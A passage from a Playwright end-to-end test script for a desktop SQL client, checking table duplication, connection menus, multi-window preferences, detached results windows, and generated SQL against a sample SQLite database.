    await duplicate.getByLabel("SQL that will run").filter({ hasText: "INSERT INTO customer_copy (" }).waitFor();
    await shot("sdb-394-duplicate-table");
    await duplicate.getByRole("button", { name: "Duplicate in a new tab", exact: true }).click();
    await duplicate.waitFor({ state: "detached" });
    const duplicatePanel = page.locator(".tab-panel:not([hidden])");
    assert.match(await duplicatePanel.locator(".cm-content").innerText(), /^CREATE TABLE customer_copy \(/);
    // A new tab: its run time is there once its first run has ended.
    await duplicatePanel.locator(RUN_TIME, { hasText: /\d ms/ }).waitFor();
    await page.waitForFunction(() => !document.querySelector(".tab-panel:not([hidden]) .editor-action-cancel"));
    assert.equal(await duplicatePanel.locator(".message-error").count(), 0, "the copy ran without an error");
    await replaceQuery(duplicatePanel, "select (select count(*) from main.customer_copy) = (select count(*) from main.customer) as same;");
    await run(duplicatePanel);
    await duplicatePanel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await duplicatePanel.getByRole("grid").focus();
    await duplicatePanel.getByRole("grid").getByRole("gridcell", { name: /^Row 1, same \(.*\): 1$/ }).waitFor();
    await replaceQuery(duplicatePanel, "drop table main.customer_copy;");
    await run(duplicatePanel);
    const dropRisk = page.getByRole("dialog", { name: "Run these statements?" });
    await dropRisk.getByRole("button", { name: "Run anyway", exact: true }).click();
    await dropRisk.waitFor({ state: "detached" });
    // The drop has started once the select's grid is gone (a run replaces the results with its
    // first event), and has ended once Cancel is gone.
    await duplicatePanel.locator(".grid-scroller").waitFor({ state: "detached" });
    await page.waitForFunction(() => !document.querySelector(".tab-panel:not([hidden]) .editor-action-cancel"));
    await page.keyboard.press("Control+w");
    await tables.click();
    await customer.waitFor({ state: "detached" });
  }

  step("connection menu: every action once, from a right click or the keyboard, and no row buttons");
  {
    const shopRow = page.locator('.connection-row:has-text("Shop (SQLite)")');
    assert.equal(await shopRow.locator("button:not(.twisty):not(.connection-tag)").count(), 0, "a connection row has no ⋯ or + button");
    const menu = await connectionMenu("Shop (SQLite)");
    const labels = () => menu.getByRole("menuitem").evaluateAll((items) => items.map((item) => item.getAttribute("aria-label")));
    assert.deepEqual(await labels(), [
      "New query", "Open in a new window", "Open object by name…", "Refresh all schemas",
      "Edit…", "Configure filters…",
      "Back up…", "Run SQL file…",
      // Only Shop's own sessions are open here: nothing else to disconnect (SDB-395).
      "Disconnect all",
      "Duplicate", "Copy", "Paste connection", "Move to folder…",
      "Delete…",
    ]);
    await shot("sdb-102-connection-menu");
    await page.keyboard.press("Escape");
    await menu.waitFor({ state: "detached" });
    // From the keyboard: Shift+F10 on the focused row opens it on its first action, the arrows
    // move, and Escape closes it and gives the focus back to the row.
    const focused = () => page.evaluate(() => document.activeElement?.getAttribute("aria-label") ?? null);
    await shopRow.locator(".twisty").focus();
    await page.keyboard.press("Shift+F10");
    await menu.waitFor();
    assert.equal(await focused(), "New query");
    await page.keyboard.press("End");
    assert.equal(await focused(), "Delete…");
    await page.keyboard.press("ArrowDown");
    assert.equal(await focused(), "New query");
    await page.keyboard.press("Escape");
    await menu.waitFor({ state: "detached" });
    assert.ok(await shopRow.locator(".twisty").evaluate((el) => el === document.activeElement), "the focus is back on the row");
    // New query from the menu, as a double click on the name, opens a tab on this connection.
    const tabsBefore = await page.locator('.tabbar [role="tab"]').count();
    await (await connectionMenu("Shop (SQLite)")).getByRole("menuitem", { name: "New query" }).click();
    await menu.waitFor({ state: "detached" });
    await page.waitForFunction((count) => document.querySelectorAll('.tabbar [role="tab"]').length === count + 1, tabsBefore);
    await page.keyboard.press("Control+w");
    await page.waitForFunction((count) => document.querySelectorAll('.tabbar [role="tab"]').length === count, tabsBefore);
    // The whole row, not only the name, supports the same gesture.
    await shopRow.locator(".engine-icon").dblclick();
    await page.waitForFunction((count) => document.querySelectorAll('.tabbar [role="tab"]').length === count + 1, tabsBefore);
    await page.keyboard.press("Control+w");
    await page.waitForFunction((count) => document.querySelectorAll('.tabbar [role="tab"]').length === count, tabsBefore);
  }

  step("preferences follow every window: changed in the main window, shown in a connection's window, never written back from it (SDB-535)");
  {
    const storedGrid = () => page.evaluate(() => window.__TAURI_INTERNALS__.invoke("get_grid_preferences"));
    const before = await storedGrid();
    const shop = await connectionMenu("Shop (SQLite)");
    const [other] = await Promise.all([
      page.context().waitForEvent("page"),
      shop.getByRole("menuitem", { name: "Open in a new window" }).click(),
    ]);
    await other.locator(".activity-bar .settings-button").waitFor();
    const otherAppearance = async (action) => {
      await other.locator(".activity-bar .settings-button").click();
      const dialog = other.locator(".settings-dialog");
      await dialog.locator(`.settings-nav button:nth-child(${CATEGORY.appearance})`).click();
      await dialog.locator('input[name="zebra"]').waitFor();
      await action(dialog);
      await dialog.locator(".wizard-header button").click();
      await dialog.waitFor({ state: "detached" });
    };
    await otherAppearance(async (dialog) => assert.equal(await dialog.locator('input[name="zebra"]').isChecked(), before.zebra));
    // Changed in the main window: the theme and the grid's zebra rows.
    await setTheme("dark", "dark");
    await setGridLook({ zebra: !before.zebra });
    await other.waitForFunction(() => document.documentElement.dataset.theme === "dark");
    // The other window shows the grid as stored, and its own change keeps the main window's.
    await otherAppearance(async (dialog) => {
      await other.waitForFunction((zebra) => document.querySelector('input[name="zebra"]')?.checked === zebra, !before.zebra);
      await dialog.locator('input[name="nullText"]').click();
      await other.waitForFunction((nullText) => {
        const input = document.querySelector('input[name="nullText"]');
        return input?.checked === nullText && !input.matches(":disabled");
      }, !before.nullText);
    });
    await page.waitForFunction(async (nullText) => (await window.__TAURI_INTERNALS__.invoke("get_grid_preferences")).nullText === nullText, !before.nullText);
    const after = await storedGrid();
    assert.equal(after.zebra, !before.zebra, "the other window did not write the old zebra rows back");
    assert.equal(after.nullText, !before.nullText);
    // And the main window shows the other window's change.
    await withSettings("appearance", async (settings) => {
      await page.waitForFunction((nullText) => document.querySelector('input[name="nullText"]')?.checked === nullText, !before.nullText);
      assert.equal(await settings.locator('input[name="zebra"]').isChecked(), !before.zebra);
    });
    // Back as they were, from the main window; the other window closes with nothing to ask.
    await setGridLook({ zebra: before.zebra, nullText: before.nullText });
    await setTheme("light", "light");
    await other.waitForFunction(() => document.documentElement.dataset.theme === "light");
    await other.keyboard.press("Control+Shift+P");
    await other.getByRole("dialog", { name: "Command palette" }).getByRole("combobox").fill("close this window");
    await Promise.all([other.waitForEvent("close"), other.keyboard.press("Enter")]);
    assert.deepEqual(await storedGrid(), before);
  }

  // After its window block, the explorer part opens Shop's tables, under the schema main that
  // "explorer: view rows and generate SQL" expanded.
  step("windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)", { needs: ["explorer: view rows and generate SQL"] });
  {
    const context = page.context();
    // What each window copies, captured instead of the system clipboard (one list per page;
    // the main window's list, made by an earlier step, is kept).
    const captureCopies = (target) => target.evaluate(() => {
      if (window.__copied) return;
      window.__copied = [];
      navigator.clipboard.writeText = (text) => {
        window.__copied.push(text);
        return Promise.resolve();
      };
    });
    const copyAll = async (target, grid) => {
      const before = await target.evaluate(() => window.__copied.length);
      // The first data cell, as the copy step clicks it: below the 34 px header, right of the
      // row numbers (the canvas sits under the scroller, which takes the pointer).
      const box = await grid.locator(".grid-scroller").boundingBox();
      await target.mouse.click(box.x + 80, box.y + 34 + 12);
      await target.keyboard.press("Control+a");
      await target.keyboard.press("Control+c");
      await target.waitForFunction((n) => window.__copied.length === n + 1, before);
      // Rows end with a line break, the last one too, as the copy step reads them.
      return (await target.evaluate(() => window.__copied[window.__copied.length - 1])).trimEnd();
    };
    // random(): a second run could never copy the same numbers.
    const panel = await newQuery("Shop (SQLite)", "select abs(random()) as r union all select abs(random()) union all select abs(random())");
    await run(panel);
    await panel.locator(ROWS, { hasText: "3 rows" }).waitFor();
    await captureCopies(page);
    const inTab = await copyAll(page, panel);
    assert.match(inTab, /^\d+\n\d+\n\d+$/);

    // Show results in a new window: the tab keeps its editor and one line; the new window has
    // the same results panel over the same stored result.
    const [resultsPage] = await Promise.all([
      context.waitForEvent("page"),
      panel.getByRole("button", { name: "Show results in a new window" }).click(),
    ]);
    await resultsPage.locator(".results-window .grid-scroller").waitFor();
    await panel.locator(".results-detached").waitFor();
    assert.equal(await panel.locator(".results-pane").count(), 0);
    assert.match(await resultsPage.locator(".results-window .object-bar .object-table").innerText(), /^Results of /);
    await captureCopies(resultsPage);
    assert.equal(await copyAll(resultsPage, resultsPage.locator(".results-window")), inTab, "the same rows, read from the core, not run again");
    await resultsPage.screenshot({ path: join(shots, "sdb-30-results-window.png") });
    // One raised object panel, as table data (ADR-100, point 2): the object bar (the connection,
    // where the results come from, the result's tools and Re-attach results), the row edit row
    // (empty: the rows are edited in the tab, ADR-083), the grid and the status line, which says
    // so; no result tabs row for a run of one result.
    {
      // A short label on the line, the whole sentence in its tooltip and accessible description
      // (SDB-614).
      const editability = resultsPage.locator(".results-window .object-status .table-editability", { hasText: "Read-only" });
      await editability.waitFor();
      const said = await editability.evaluate((el) => ({
        label: el.textContent,
        title: el.getAttribute("title") ?? "",
        description: document.getElementById(el.getAttribute("aria-describedby") ?? "")?.textContent ?? "",
      }));
      assert.equal(said.label, "Read-only", JSON.stringify(said));
      assert.equal(said.title, "Read-only here: edit the rows in the tab", JSON.stringify(said));
      assert.equal(said.description, said.title, JSON.stringify(said));
      const look = await resultsPage.locator(".results-window .object-panel").evaluate((el) => {
        const style = getComputedStyle(el);
        const probe = document.createElement("span");
        probe.style.borderColor = getComputedStyle(document.documentElement).getPropertyValue("--line-strong").trim();
        document.body.append(probe);
        const lineStrong = getComputedStyle(probe).borderTopColor;
        probe.remove();
        const edit = el.querySelector(".object-edit-row");
        return {
          rows: [...el.children].map((child) => child.classList[0]),
          shadow: style.boxShadow,
          border: style.borderTopColor,
          lineStrong,
          logo: !!el.querySelector(".object-bar .engine-icon"),
          tools: !!el.querySelector(".object-bar .object-tools .result-tools .export-button"),
          reattach: [...el.querySelectorAll(".object-bar > button")].map((b) => b.textContent),
          editShown: !!edit && edit.getClientRects().length > 0,
          resultTabs: el.querySelectorAll(".result-tabs, .result-tab-list").length,
        };
      });
      assert.deepEqual(look.rows, ["object-bar", "results-pane"], JSON.stringify(look));
      assert.notEqual(look.shadow, "none", "the results window's panel is raised");
      assert.equal(look.border, look.lineStrong, "the raised panel's border is --line-strong");
      assert.ok(look.logo && look.tools && look.reattach.includes("Re-attach results"), JSON.stringify(look));
      assert.equal(look.editShown, false, "no row edit bar: the window's grid is read-only");
      assert.equal(look.resultTabs, 0, "one result: nothing to pick");
      await resultsPage.screenshot({ path: join(shots, "sdb-611-result-window-light.png") });
      // Through Settings in the main window; the results window follows it (SDB-535).
      await setTheme("dark", "dark");
      await resultsPage.waitForFunction(() => document.documentElement.dataset.theme === "dark");
      await resultsPage.screenshot({ path: join(shots, "sdb-611-result-window-dark.png") });
      await setTheme("light", "light");
      await resultsPage.waitForFunction(() => document.documentElement.dataset.theme === "light");
    }
    await shot("sdb-30-results-detached-tab");
    // Re-attach: the window closes and the tab shows the same result again, still not run again.
    await Promise.all([
      resultsPage.waitForEvent("close"),
      resultsPage.getByRole("button", { name: "Re-attach results" }).click(),
    ]);
    await panel.locator(".results-detached").waitFor({ state: "detached" });
    assert.equal(await copyAll(page, panel), inTab);

    // A connection in its own window: its own tab and session, its explorer offering only it.
    const shop = await connectionMenu("Shop (SQLite)");
    const [connectionPage] = await Promise.all([
      context.waitForEvent("page"),
      shop.getByRole("menuitem", { name: "Open in a new window" }).click(),
    ]);
    const ownPanel = connectionPage.locator(".tab-panel:not([hidden])");
    await ownPanel.locator(".status-connected").waitFor();
    assert.equal(await connectionPage.locator(".connection-row").count(), 1);
    await ownPanel.locator(".cm-content").click();
    await connectionPage.keyboard.insertText("select 41 + 1 as answer");
    await ownPanel.locator(".cm-content").click();
    await connectionPage.keyboard.press("Control+Shift+Enter");
    await ownPanel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await captureCopies(connectionPage);
    assert.equal(await copyAll(connectionPage, ownPanel), "42");
    await connectionPage.screenshot({ path: join(shots, "sdb-30-connection-window.png") });
    // Closing it asks about its own tab only (its SQL is kept nowhere else), then closes its
    // session and none of the main window's.
    await connectionPage.keyboard.press("Control+Shift+P");
    const palette = connectionPage.getByRole("dialog", { name: "Command palette" });
    await palette.getByRole("combobox").fill("close this window");
    await connectionPage.keyboard.press("Enter");
    const question = connectionPage.getByRole("dialog", { name: "Close the window with SQL that is not saved?" });
    await question.waitFor();
    await Promise.all([
      connectionPage.waitForEvent("close"),
      question.getByRole("button", { name: "Close and discard" }).click(),
    ]);
    // The main window's tab still has its session: it runs at once, with no question.
    await panel.locator(".status-connected").waitFor();
    await panel.locator(".cm-content").click();
    await page.keyboard.press("Control+a");
    await page.keyboard.insertText("select 'still connected' as s");
    await run(panel);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    assert.equal(await copyAll(page, panel), "still connected");
    await page.keyboard.press("Control+w");
  }
  // Objects are in folders by type (ADR-024), with how many each holds.
  const tablesFolder = page.getByRole("button", { name: "Expand or collapse Tables", exact: true });
  assert.equal(await tablesFolder.evaluate((el) => getComputedStyle(el).cursor), "pointer");
  assert.equal(await tablesFolder.locator(".muted").innerText(), "3");
  await tablesFolder.click();
  await page.getByRole("button", { name: "Expand or collapse Views", exact: true }).click();
  const ordersNode = page.getByRole("button", { name: "Expand or collapse orders", exact: true });
  const tabsBeforeGeneratedSql = await page.getByRole("tab").count();
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate SQL" }).click();
  await page.getByRole("menuitem", { name: "Generate UPDATE", exact: true }).click();
  const generatedDialog = page.getByRole("dialog", { name: "Generated SQL" });
  const generatedEditor = generatedDialog.getByRole("textbox", { name: "SQL editor" });
  await generatedEditor.waitFor();
  assert.match(await generatedEditor.inputValue(), /^UPDATE orders\nSET\n/);
  assert.equal(await page.getByRole("tab").count(), tabsBeforeGeneratedSql);
  const copiedBeforeSql = await page.evaluate(() => window.__copied.length);
  await generatedEditor.fill("SELECT 42;");
  await generatedDialog.getByRole("button", { name: "Copy", exact: true }).click();
  assert.equal(await copied(copiedBeforeSql + 1), "SELECT 42;");
  await shot("05f-generated-update");
  await generatedDialog.getByRole("button", { name: "Close", exact: true }).click();
  await page.getByRole("button", { name: "Expand or collapse big_orders", exact: true }).click({ button: "right" });
  assert.equal(await page.getByRole("menuitem", { name: "Generate DELETE", exact: true }).count(), 0);
  await page.getByRole("menuitem", { name: "Open as SQL" }).click();
  await panel.locator(".cm-content", { hasText: "FROM big_orders" }).waitFor();
  assert.equal((await panel.locator(".cm-content").innerText()).trimEnd(), "SELECT *\nFROM big_orders\nLIMIT 100;");
  // "Edit source" on a view (ADR-047): the statement that replaces it opens in a new tab, not
  // run; SQLite has no OR REPLACE, so it drops the view first.
  await page.getByRole("button", { name: "Expand or collapse big_orders", exact: true }).click({ button: "right" });
  await page.getByRole("menuitem", { name: "Edit source" }).click();
  await panel.locator(".cm-content", { hasText: "DROP VIEW IF EXISTS big_orders;" }).waitFor();
  assert.equal(
    (await panel.locator(".cm-content").innerText()).trimEnd(),
    "DROP VIEW IF EXISTS big_orders;\nCREATE VIEW big_orders as select * from orders where total > 500;",
  );
  // A view's dependencies (SDB-393): SQLite reads the tables it uses from the program it
  // compiles for the view, and says what it does not record.
  {
    const viewRow = page.getByRole("button", { name: "Expand or collapse big_orders", exact: true });
    const viewNode = page.locator(".node", { has: viewRow }).last();
    await viewRow.locator(".twisty").click();
    await viewNode.getByRole("button", { name: "Dependencies", exact: true }).click();
    const dependencies = page.getByRole("region", { name: "Dependencies of big_orders" });
    await dependencies.locator("tbody tr", { hasText: "orders" }).waitFor();
    assert.deepEqual(
      (await dependencies.locator("tbody tr").first().locator("td").allInnerTexts()).slice(0, 4),
      ["Uses", "Table", "orders", "—"],
    );
    await dependencies.getByText("The engine does not record every dependency of these kinds", { exact: false }).waitFor();
    await shot("sdb-393-dependencies");
    await page.keyboard.press("Control+w");
    await dependencies.waitFor({ state: "detached" });
    await viewRow.locator(".twisty").click();
  }
  // A trigger's definition, as SQLite keeps it, opens in a new tab and does not run.
  await page.getByRole("button", { name: "Expand or collapse Triggers", exact: true }).click();
  const triggerNode = page.getByRole("button", { name: "product_stock_check: open its definition", exact: true });
  assert.equal(await triggerNode.locator(".muted").innerText(), "on product");
  await triggerNode.dblclick();
  await panel.locator(".cm-content", { hasText: "CREATE TRIGGER product_stock_check" }).waitFor();
  assert.match((await panel.locator(".cm-content").innerText()).trimEnd(), /^CREATE TRIGGER product_stock_check before update of stock on product[\s\S]*end;$/);
  await shot("05g-trigger-definition");
  // A table exposes all five detail folders, including its own triggers.
  const productNode = page.getByRole("button", { name: "Expand or collapse product", exact: true });
  assert.equal(await productNode.locator(".twisty").evaluate((el) => getComputedStyle(el).cursor), "pointer");
  assert.equal(await productNode.locator(".label").evaluate((el) => getComputedStyle(el).cursor), "pointer");
  await productNode.locator(".label").click();
  assert.equal(await productNode.getAttribute("aria-expanded"), "false");
  await productNode.locator(".twisty").click();
  assert.equal(await productNode.getAttribute("aria-expanded"), "true");
  await productNode.focus();
  await page.keyboard.press("Enter");
  assert.equal(await productNode.getAttribute("aria-expanded"), "false");
  await productNode.locator(".twisty").click();
  const productChildren = productNode.locator("xpath=..");
  for (const folder of ["Columns", "Constraints", "Foreign keys", "Indexes", "Triggers"]) {
    const folderNode = productChildren.getByRole("button", { name: `Expand or collapse ${folder}`, exact: true });
    await folderNode.waitFor();
    const expanded = await folderNode.getAttribute("aria-expanded");
    await folderNode.locator(".label").click();
    assert.equal(await folderNode.getAttribute("aria-expanded"), expanded);
    await folderNode.locator(".label").dblclick();
    const overview = page.getByRole("region", { name: `${folder} of product` });
    await overview.waitFor();
    if (folder === "Columns") {
      await page.waitForFunction(() => {
        const bar = document.querySelector(".tabbar")?.getBoundingClientRect();
        const active = document.querySelector(".tabbar .tab.active")?.getBoundingClientRect();
        return bar && active && active.left >= bar.left && active.right <= bar.right;
      });
      await shot("05f-tabs-metadata");
    }
    const overviewWidth = await overview.evaluate((el) => ({ view: el.getBoundingClientRect().width, panel: el.parentElement.getBoundingClientRect().width }));
    assert.ok(Math.abs(overviewWidth.view - overviewWidth.panel) < 1, JSON.stringify(overviewWidth));
    assert.equal(await folderNode.getAttribute("aria-expanded"), expanded);
    if (folder === "Triggers") await overview.getByText("product_stock_check", { exact: true }).waitFor();
    if (folder === "Columns") {
      await overview.getByText("stock", { exact: true }).waitFor();
      await overview.getByRole("row").filter({ hasText: "stock" }).getByRole("button", { name: "Rename…" }).click();
      const rename = page.getByRole("dialog", { name: "Rename column stock of product" });
      await rename.getByLabel("SQL that will run").waitFor();
      await rename.getByRole("button", { name: "Cancel" }).click();
      await overview.getByRole("checkbox", { name: "Select column stock" }).check();
      await overview.getByRole("button", { name: "New index on (stock)" }).click();
      await panel.locator(".cm-content", { hasText: "CREATE INDEX" }).waitFor();
      await page.keyboard.press("Control+w");
      await overview.waitFor();
      // Create a column via the form; SQL is reviewed and run in an editor first.
      await overview.getByRole("button", { name: "Add…" }).click();
      const addColumn = page.getByRole("dialog", { name: "Add to Columns of product" });
      await addColumn.getByLabel("Name", { exact: true }).fill("smoke_added");
      await addColumn.getByRole("combobox", { name: "Data type", exact: true }).selectOption("INTEGER");
      await addColumn.getByRole("combobox", { name: "Data type", exact: true }).selectOption("__custom__");
      await addColumn.getByLabel("Custom data type").fill("INTEGER");
      await shot("05f-add-column-form");
      await darkShot("05f-add-column-form-dark");
      await addColumn.getByRole("button", { name: "Open SQL" }).click();
      await panel.locator(".cm-content", { hasText: "ALTER TABLE product ADD COLUMN smoke_added INTEGER;" }).waitFor();
      await run(panel);
      await panel.getByText(/Statement 1: (OK|0 rows)/).waitFor();
      await page.keyboard.press("Control+w");
      await overview.getByRole("button", { name: "Refresh" }).click();
      const addedRow = overview.getByText("smoke_added", { exact: true }).locator("xpath=..");
      await addedRow.getByRole("button", { name: "Drop…" }).click();
      const dropAdded = page.getByRole("dialog", { name: "Drop smoke_added?" });
      await dropAdded.getByRole("button", { name: "Cancel" }).waitFor();
      assert.ok(await dropAdded.getByRole("button", { name: "Cancel" }).evaluate((button) => document.activeElement === button), "destructive confirmation starts on Cancel");
      await dropAdded.getByLabel("SQL that will run").filter({ hasText: "DROP COLUMN smoke_added" }).waitFor();
      await dropAdded.getByRole("button", { name: "Drop", exact: true }).click();
      await overview.getByText("smoke_added", { exact: true }).waitFor({ state: "detached" });
      // Edit columns with the form (ADR-047): the core writes one script that follows the form;
      // SQLite rebuilds the table, so the risk dialog asks before its DROP TABLE runs.
      await overview.getByRole("button", { name: "Edit columns…" }).click();
      const editColumns = page.getByRole("dialog", { name: "Edit columns of product" });
      await editColumns.getByLabel("SQL that will run").filter({ hasText: "Nothing has changed yet." }).waitFor();
      assert.ok(await editColumns.getByRole("button", { name: "Apply changes" }).isDisabled());
      await editColumns.getByLabel("Default of stock").fill("5");
      await editColumns.getByLabel("Type of price").fill("NUMERIC");
      await editColumns.getByLabel("SQL that will run").filter({ hasText: "INSERT INTO _spelaion_rebuild_product" }).waitFor();
      await editColumns.getByLabel("SQL that will run").filter({ hasText: "stock integer DEFAULT 5" }).waitFor();
      assert.equal(await editColumns.getByText("Changed", { exact: true }).count(), 2);
      await shot("sdb-21-edit-columns");
      await darkShot("sdb-21-edit-columns-dark");
      await editColumns.getByRole("button", { name: "Apply changes" }).click();
      const rebuildRisk = page.getByRole("dialog", { name: "Run these statements?" });
      await rebuildRisk.getByText(/DROP TABLE product/).first().waitFor();
      await shot("sdb-21-rebuild-confirmation");
      await rebuildRisk.getByRole("button", { name: /^Run anyway/ }).click();
      await editColumns.waitFor({ state: "detached" });
      const stockRow = overview.getByRole("row").filter({ hasText: "stock" });
      await stockRow.getByRole("cell", { name: "5", exact: true }).waitFor();
      await overview.getByRole("row").filter({ hasText: "price" }).getByRole("cell", { name: "NUMERIC", exact: true }).waitFor();
      // The same form on one column, from the explorer's column menu, can open its SQL instead.
      const productColumns = productChildren.getByRole("button", { name: "Expand or collapse Columns", exact: true }).locator("xpath=..");
      if (await productChildren.getByRole("button", { name: "Expand or collapse Columns", exact: true }).getAttribute("aria-expanded") !== "true") {
        await productChildren.getByRole("button", { name: "Expand or collapse Columns", exact: true }).locator(".twisty").click();
      }
      await productColumns.locator(".leaf-row", { hasText: /^name/ }).click({ button: "right" });
      await page.getByRole("menuitem", { name: "Edit column…" }).click();
      const editName = page.getByRole("dialog", { name: "Edit column name of product" });
      await editName.getByLabel("name is nullable").check();
      await editName.getByLabel("SQL that will run").filter({ hasText: "name text," }).waitFor();
      await editName.getByRole("button", { name: "Open in editor" }).click();
      await panel.locator(".cm-content", { hasText: "INSERT INTO _spelaion_rebuild_product" }).waitFor();
      await page.keyboard.press("Control+w");
      await overview.waitFor();
      // A lost metadata session must not reconnect or repeat its catalog read by itself.
      const detailsSession = (await page.locator(".tabbar .tab.active").getAttribute("id")).replace("workspace-", "");
      await page.evaluate((session) => window.__TAURI_INTERNALS__.invoke("plugin:event|emit", {
        event: "session-lost", payload: { session, reason: "Test connection lost" },
      }), detailsSession);
      await overview.getByRole("button", { name: "Reconnect" }).waitFor();
      await folderNode.locator(".label").dblclick();
      await overview.getByRole("button", { name: "Reconnect" }).waitFor();
      await overview.getByRole("button", { name: "Reconnect" }).click();
      await overview.getByText("Reconnected. Refresh to load the metadata again.").waitFor();
      assert.equal(await overview.getByText("stock", { exact: true }).count(), 0);
      await overview.getByRole("button", { name: "Refresh" }).click();
      await overview.getByText("stock", { exact: true }).waitFor();
    }
    if (folder === "Constraints" || folder === "Foreign keys") assert.ok(await overview.getByRole("button", { name: "Add…" }).isDisabled());
    if (folder === "Indexes" || folder === "Triggers") {
      await overview.getByRole("button", { name: "Add…" }).click();
      const add = page.getByRole("dialog", { name: `Add to ${folder} of product` });
      await add.getByLabel("Name", { exact: true }).fill(folder === "Indexes" ? "smoke_new_index" : "smoke_new_trigger");
      if (folder === "Indexes") await add.getByLabel("stock", { exact: true }).check();
      else await add.getByLabel("Trigger statement").fill("SELECT 1");
      if (folder === "Triggers") await shot("05f-add-trigger-form");
      await add.getByRole("button", { name: "Open SQL" }).click();
      await panel.locator(".cm-content", { hasText: folder === "Indexes" ? "CREATE INDEX smoke_new_index" : "CREATE TRIGGER smoke_new_trigger" }).waitFor();
      await page.keyboard.press("Control+w");
      await overview.waitFor();
    }
    await page.keyboard.press("Control+w");
    await overview.waitFor({ state: "detached" });
  }
  // The arrow still expands the folder and exposes its entries.
  const productTriggers = productChildren.getByRole("button", { name: "Expand or collapse Triggers", exact: true });
  if (await productTriggers.getAttribute("aria-expanded") === "true") await productTriggers.locator(".twisty").click();
  await productTriggers.locator(".twisty").click();
  await productChildren.getByRole("button", { name: "product_stock_check: open its definition", exact: true }).waitFor();
  await productNode.locator(".twisty").click();
  // A table holds folders of its columns (open), constraints, foreign keys and indexes.
  await ordersNode.locator(".twisty").click();
  const ordersChildren = ordersNode.locator("xpath=..");
  const columnsFolder = ordersChildren.getByRole("button", { name: "Expand or collapse Columns", exact: true });
  await columnsFolder.waitFor();
  assert.equal(await columnsFolder.getAttribute("aria-expanded"), "true");
  // DBeaver's Advanced Copy (Ctrl+Shift+C): a column's name qualified as the core writes it.
  const copiedBeforeColumn = await page.evaluate(() => window.__copied.length);
  await ordersChildren.locator(".leaf-row", { hasText: "customer_id" }).first().focus();
  await page.keyboard.press("Control+Shift+c");
  assert.equal(await copied(copiedBeforeColumn + 1), "orders.customer_id");
  await ordersChildren.getByRole("button", { name: "Expand or collapse Constraints", exact: true }).locator(".twisty").click();
  await ordersChildren.locator(".row", { hasText: "PRIMARY KEY (id)" }).waitFor();
  await ordersChildren.getByRole("button", { name: "Expand or collapse Foreign keys", exact: true }).locator(".twisty").click();
  await ordersChildren.locator(".row", { hasText: "(customer_id) → customer (id)" }).waitFor();
  await ordersChildren.getByRole("button", { name: "Expand or collapse Indexes", exact: true }).locator(".twisty").click();
  await ordersChildren.getByRole("button", { name: "orders_customer: open its definition", exact: true }).dblclick();
  await panel.locator(".cm-content", { hasText: "CREATE INDEX orders_customer" }).waitFor();
  assert.equal((await panel.locator(".cm-content").innerText()).trimEnd(), "CREATE INDEX orders_customer on orders (customer_id);");
  await shot("05g-table-folders");
  await ordersNode.locator(".twisty").click();
  // "Generate DDL": the table's CREATE and indexes in an editable preview.
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate SQL" }).click();
  const generateMenu = page.getByRole("menu", { name: "Generate SQL" });
  await generateMenu.waitFor();
  assert.equal(await generateMenu.evaluate((el) => getComputedStyle(el).overflowY), "auto");
  assert.equal(await generateMenu.evaluate((el) => el.parentElement === document.body), true);
  await page.getByRole("menuitem", { name: "Generate DDL" }).click();
  await generatedEditor.waitFor();
  const ordersDdl = (await generatedEditor.inputValue()).trimEnd();
  assert.match(ordersDdl, /^CREATE TABLE orders \(/);
  assert.ok(ordersDdl.endsWith("CREATE INDEX orders_customer on orders (customer_id);"), ordersDdl);
  await generatedDialog.getByRole("button", { name: "Close", exact: true }).click();
  // Rows by a list of keys.
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate SQL" }).click();
  await page.getByRole("menuitem", { name: "Generate SELECT … WHERE key IN" }).click();
  await generatedEditor.waitFor();
  assert.ok((await generatedEditor.inputValue()).trimEnd().endsWith("FROM orders\nWHERE id IN (:id_1, :id_2, :id_3);"));
  await generatedDialog.getByRole("button", { name: "Close", exact: true }).click();
  // The engine decides what else: SQLite has an upsert, and no MERGE.
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate SQL" }).click();
  await page.getByRole("menuitem", { name: "Generate upsert (INSERT or UPDATE)" }).waitFor();
  assert.equal(await page.getByRole("menuitem", { name: "Generate MERGE" }).count(), 0);
  await page.getByRole("menuitem", { name: "Generate upsert (INSERT or UPDATE)" }).click();
  await generatedEditor.waitFor();
  assert.ok((await generatedEditor.inputValue()).includes("ON CONFLICT (id) DO UPDATE SET"));
  await generatedDialog.getByRole("button", { name: "Close", exact: true }).click();
  // UPDATE … FROM a source of values; SQLite has no DELETE … USING.
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate SQL" }).click();
  await page.getByRole("menuitem", { name: "Generate UPDATE … FROM" }).waitFor();
  assert.equal(await page.getByRole("menuitem", { name: "Generate DELETE … USING" }).count(), 0);
  await page.getByRole("menuitem", { name: "Generate UPDATE … FROM" }).click();
  await generatedEditor.waitFor();
  assert.match(await generatedEditor.inputValue(), /^UPDATE orders AS target\nSET\n/);
  assert.ok((await generatedEditor.inputValue()).includes("WHERE target.id = source.id"));
  await generatedDialog.getByRole("button", { name: "Close", exact: true }).click();
  // Ctrl+click chooses tables; their menu joins them on the foreign keys between them.
  const customerRow = page.getByRole("button", { name: "Expand or collapse customer", exact: true });
  await ordersNode.click({ modifiers: ["Control"] });
  await customerRow.click({ modifiers: ["Control"] });
  assert.equal(await ordersNode.getAttribute("aria-selected"), "true");
  assert.equal(await customerRow.getAttribute("aria-selected"), "true");
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate SQL" }).click();
  await page.getByRole("menuitem", { name: "Generate INNER JOIN of the 2 chosen tables" }).click();
  await generatedEditor.waitFor();
  assert.equal((await generatedEditor.inputValue()).trimEnd(), "SELECT *\nFROM orders o\nINNER JOIN customer c ON c.id = o.customer_id;");
  await generatedDialog.getByRole("button", { name: "Close", exact: true }).click();
  // Copy takes every chosen table, one name per line.
  const copiedBeforeNames = await page.evaluate(() => window.__copied.length);
  await ordersNode.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Copy 2 names" }).click();
  assert.equal(await copied(copiedBeforeNames + 1), "orders\ncustomer");
